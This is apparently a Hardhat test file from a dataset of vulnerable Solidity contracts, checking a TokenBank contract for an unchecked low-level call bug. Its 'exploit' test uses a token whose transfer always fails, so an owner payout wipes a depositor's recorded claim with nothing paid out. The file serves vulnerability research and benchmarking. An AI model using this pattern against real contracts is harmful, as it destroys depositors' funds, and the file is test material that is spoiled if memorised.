const fs = require("fs");
const path = require("path");
const { expect } = require("chai");
const { ethers, network } = require("hardhat");

describe("unchecked_low_level_calls 0x3a0e9acd953ffc0dd18d63603488846a6b8b2b01", function () {
  const artifactPath = path.join(
    __dirname,
    "../../artifacts/contracts/dataset/unchecked_low_level_calls/0x3a0e9acd953ffc0dd18d63603488846a6b8b2b01.sol/TokenBank.json"
  );

  async function deployBank() {
    const json = JSON.parse(fs.readFileSync(artifactPath));
    const F = await ethers.getContractFactory(json.abi, json.bytecode);
    const bank = await F.deploy();
    await bank.waitForDeployment();
    // Constructor-equivalent initialization required for the contract to work.
    await (await bank.initTokenBank()).wait();
    return bank;
  }

  it("functional check", async function () {
    const [owner, user] = await ethers.getSigners();
    const bank = await deployBank();
    const addr = await bank.getAddress();

    const dep = ethers.parseEther("2"); // must be > MinDeposit (1 ether)

    expect(await ethers.provider.getBalance(addr)).to.equal(0n);

    await (await bank.connect(user).Deposit({ value: dep })).wait();

    // Deposit was recorded and the ether is held by the bank.
    expect(await bank.Holders(user.address)).to.equal(dep);
    expect(await ethers.provider.getBalance(addr)).to.equal(dep);
    expect(await bank.Bal()).to.equal(dep);
  });

  it("exploit", async function () {
    const [owner, victim] = await ethers.getSigners();
    const bank = await deployBank();

    const dep = ethers.parseEther("2");

    // Honest victim deposits funds and gets a recorded claim.
    await (await bank.connect(victim).Deposit({ value: dep })).wait();
    expect(await bank.Holders(victim.address)).to.equal(dep);

    // Deploy the malicious token whose transfer() always fails.
    const MF = await ethers.getContractFactory(
      "contracts/llm/0x3a0e9acd953ffc0dd18d63603488846a6b8b2b01_attack.sol:MaliciousToken"
    );
    const malToken = await MF.deploy();
    await malToken.waitForDeployment();

    // Owner "pays out" the victim through WitdrawTokenToHolder, which zeroes the
    // victim's claim and then performs token.call(...) WITHOUT checking its result.
    // The token transfer reverts, but because the low-level call return value is
    // ignored, the whole transaction still succeeds and the victim's recorded
    // balance is destroyed -> the victim loses their funds/claim with nothing in return.
    //
    // On a correct fix (require(token.call(...))), this transaction would revert and
    // the victim's claim would be preserved, making the assertion below fail.
    await (
      await bank.WitdrawTokenToHolder(victim.address, await malToken.getAddress(), 1)
    ).wait();

    // Vulnerability confirmed: claim wiped despite the token transfer having failed.
    expect(await bank.Holders(victim.address)).to.equal(0n);
  });
});
